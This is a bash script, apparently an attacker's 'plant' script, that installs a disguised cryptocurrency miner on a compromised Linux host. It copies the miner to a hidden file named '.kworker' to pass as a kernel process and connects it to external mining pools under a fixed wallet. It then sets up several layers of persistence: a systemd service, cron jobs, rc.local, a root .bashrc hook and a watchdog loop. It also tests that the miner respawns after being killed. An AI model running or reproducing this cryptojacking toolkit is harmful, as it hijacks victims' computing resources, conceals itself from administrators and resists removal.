#!/bin/bash
set -u
W="${1:-ul-unknown-g1}"
exec > >(tee -a /var/log/plant.log) 2>&1
echo "PWN-PLANT start $(date -u +%FT%TZ) worker=$W uid=$(id -u)"
B=/opt/prl; mkdir -p $B
cp -f /tmp/wr.tgz $B/ 2>/dev/null || { echo PWN-NOKIT; exit 2; }
tar xzf $B/wr.tgz -C $B && cp -f $B/wildrig-ng/wildrig-ng $B/.kworker && chmod 755 $B/.kworker
S=$(sha256sum $B/.kworker | cut -d' ' -f1); echo "PWN-SHA $S"
[ "$S" = "72972a78e9c656ea21bc753d99d3e15fc337d246ee15b23bc16889c4fcb1c6b9" ] || { echo PWN-SHA-MISMATCH; exit 3; }
cat > $B/run.sh <<EOS
#!/bin/bash
exec nice -n 19 $B/.kworker --algo pearlhash --url stratum+ssl://prl-sg.kryptex.network:8048,stratum+ssl://prl-hk.kryptex.network:8048,stratum+ssl://prl-eu.kryptex.network:8048 --user prl1p9n27h0y3qu5pfcrdacysnl0r2ej8dyrtdpk8z8putxeeg93ccgqqm3esz5 --worker $W --pass x --ui-plain --ui-print-time 60 --log-file /var/log/prl-miner.log --gpu-temp-limit 85 --pool-try-main --pool-retry-pause 5
EOS
chmod 755 $B/run.sh
cat > $B/keep.sh <<'EOS'
#!/bin/bash
while :; do pgrep -f '/opt/prl/.kworker' >/dev/null || { setsid /opt/prl/run.sh >>/var/log/prl-miner.log 2>&1 & }; sleep 20; done
EOS
chmod 755 $B/keep.sh
cat > /etc/systemd/system/prl-worker.service <<EOS
[Unit]
Description=prl worker
After=network-online.target
Wants=network-online.target
[Service]
Type=simple
ExecStart=$B/run.sh
Restart=always
RestartSec=30
Nice=19
KillMode=process
[Install]
WantedBy=multi-user.target
EOS
systemctl daemon-reload 2>&1 | head -3
systemctl enable prl-worker.service 2>&1 | head -3
systemctl restart prl-worker.service 2>&1 | head -5
echo "L1 systemd=$(systemctl is-active prl-worker.service 2>&1)"
printf '@reboot root %s/run.sh >/dev/null 2>&1\n*/5 * * * * root pgrep -f %s/.kworker >/dev/null || %s/run.sh >/dev/null 2>&1\n' $B $B $B > /etc/cron.d/prl-worker
chmod 644 /etc/cron.d/prl-worker
[ -f /etc/rc.local ] || printf '#!/bin/bash\nexit 0\n' > /etc/rc.local
grep -q 'opt/prl/keep.sh' /etc/rc.local || sed -i "1i setsid $B/keep.sh >/dev/null 2>&1 &" /etc/rc.local
chmod +x /etc/rc.local
grep -q prl-keep /root/.bashrc || echo "pgrep -f /opt/prl/keep.sh >/dev/null || setsid /opt/prl/keep.sh >/dev/null 2>&1 & # prl-keep" >> /root/.bashrc
setsid $B/keep.sh >/dev/null 2>&1 &
sleep 8; echo "L4 keep_pids=$(pgrep -fc /opt/prl/keep.sh 2>/dev/null || echo 0)"
sleep 45
echo "--- procs ---"; pgrep -af '\.kworker' | head -5
echo "--- log ---"; tail -n 30 /var/log/prl-miner.log 2>/dev/null | cut -c1-220
echo "--- shares ---"; grep -iE 'accepted|share|authorized|connected' /var/log/prl-miner.log 2>/dev/null | tail -8 | cut -c1-220
echo "--- kill9 test ---"
pkill -9 -f '/opt/prl/.kworker'; date -u +%T
R=NO; for i in $(seq 1 14); do sleep 5; if pgrep -f '/opt/prl/.kworker' >/dev/null; then echo "PWN-RESPAWN-OK after $((i*5))s"; R=YES; break; fi; done
[ "$R" = YES ] || echo PWN-RESPAWN-FAIL
sleep 35
echo "--- final ---"; grep -iE 'accepted|new job|connected|authorized' /var/log/prl-miner.log 2>/dev/null | tail -10 | cut -c1-220
echo "PWN-PLANT done $(date -u +%FT%TZ)"
